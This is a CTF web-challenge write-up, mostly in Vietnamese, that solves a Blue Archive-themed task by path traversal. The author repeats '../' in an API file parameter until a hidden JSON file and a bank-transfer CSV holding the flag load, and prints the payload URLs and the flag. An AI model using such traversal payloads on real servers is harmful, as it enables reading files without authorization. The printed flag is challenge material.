# Yuuka's suspicion

>You are Hayase Yuuka, a student from Millennium Science School. You have a bit of a tsundere streak, but most importantly, you are VERY, VERY suspicious of your Sensei. He keeps insisting that he isn't hiding anything from you. Hmph! As if you'd believe that! You've decided to sneak into his Shittim Chest and uncover all his little secrets. It's not like you're curious or anything! You're just making sure he isn't wasting school funds on something suspicious. But first, you have to find a way into SCHALE's files. It shouldn't be too hard, right? After all, you're from Millennium Science School!
.
**hint:** 
-Have you ever heard of CVE?
-Sensei must have put a path where Yuuka can travel !
**author:** yuwkaa
**category:** web

# Solve
- truy cập trang web:
ta thấy 1 thứ đáng ngờ.
![image](https://hackmd.io/_uploads/Bk3eWu3lXg.png)

mở lên thử:
![image](https://hackmd.io/_uploads/r1Q8WOngmx.png)
sau đó thử `F12`, xem `source code` và `cookie` nhưng đáng tiếc là không có gì đáng ngờ.
- tình hình có vẻ không khả quan lắm. Dựa vào hint đầu tiên, ta search thử CVE của author `yuwkaa`:)
![image](https://hackmd.io/_uploads/BymAT_3eme.png)

>Actually, `yuwkaa` has more than 1 CVE. But somehow, I found the CVE, which is used to solve this challenge. **thank god!!**. [link of Yuwkaa's CVE.](https://www.cve.org/CVERecord?id=CVE-2026-125753)

CVE:
![image](https://hackmd.io/_uploads/SydlmYheml.png)

:::warning
Ta kì vọng sẽ tìm được lỗi `Path Traversal`. Thông qua, `api/blogging/files/{name}`
:::
- sau đó, ta dành thời gian để khám phá web, và tìm thấy post `Yuuka came by again`. Ta có thể thấy, post này có vẻ **khá được đầu tư**. Và với tư duy của một kỹ sư, ta nhận ra có vẻ sẽ có gì đó đáng ngờ ở đây.

một vài `manh mối` ta tìm được:
- ![image](https://hackmd.io/_uploads/HJtkSK3x7x.png)

-> file `students.json` và `cover.png` có vẻ nên được lưu ý. 

Và:
- ![image](https://hackmd.io/_uploads/ByfTVK3g7x.png)

-> file `students.json` và `cover.png` có vẻ sẽ ở cùng thư mục.
Bật `F12`, ta tìm được:
```html
<img
    src="/api/blogging/files/www?name=cover.jpg"
    alt="SCHALE main office">
<figcaption>
```
**--> ta quyết định tìm cách truy cập `students.json`.**
Payload:
```
http://45.122.249.68:10378/api/blogging/files/www?name=files/students.json
```
:::warning
Nhận thấy trang trả về `not_found.html`. mình quyết định BruteForce thêm `../` trước `files/students.json` cho tới khi thành công

:::
Và sau 4 lần thêm `../`, ta đã thành công tìm được Payload:
```
http://45.122.249.68:10378/api/blogging/files/www?name=../../../../files/students.json
```
![image](https://hackmd.io/_uploads/BkX0Ocnx7e.png)


Kéo xuống cuối trang:
```
"files": {
    "schale_bank_transfer": "schale_bank_transfer_2026-11.csv"
 }
```
Tìm cách truy cập `file đáng ngờ này` bằng Payload:
```
http://45.122.249.68:10378/api/blogging/files/www?name=../../../../files/schale_bank_transfer_2026-11.csv
```
:::warning
thay `students.json` bằng `schale_bank_transfer_2026-11.csv`
:::

🎉 AND BOOM WE FOUND THE FLAG!! 
![image](https://hackmd.io/_uploads/S1ZPL52eQe.png)

# flag
W1{1_kn3w_y0u_4r3_h1d1ng_s0m3th1ng_s3ns31}
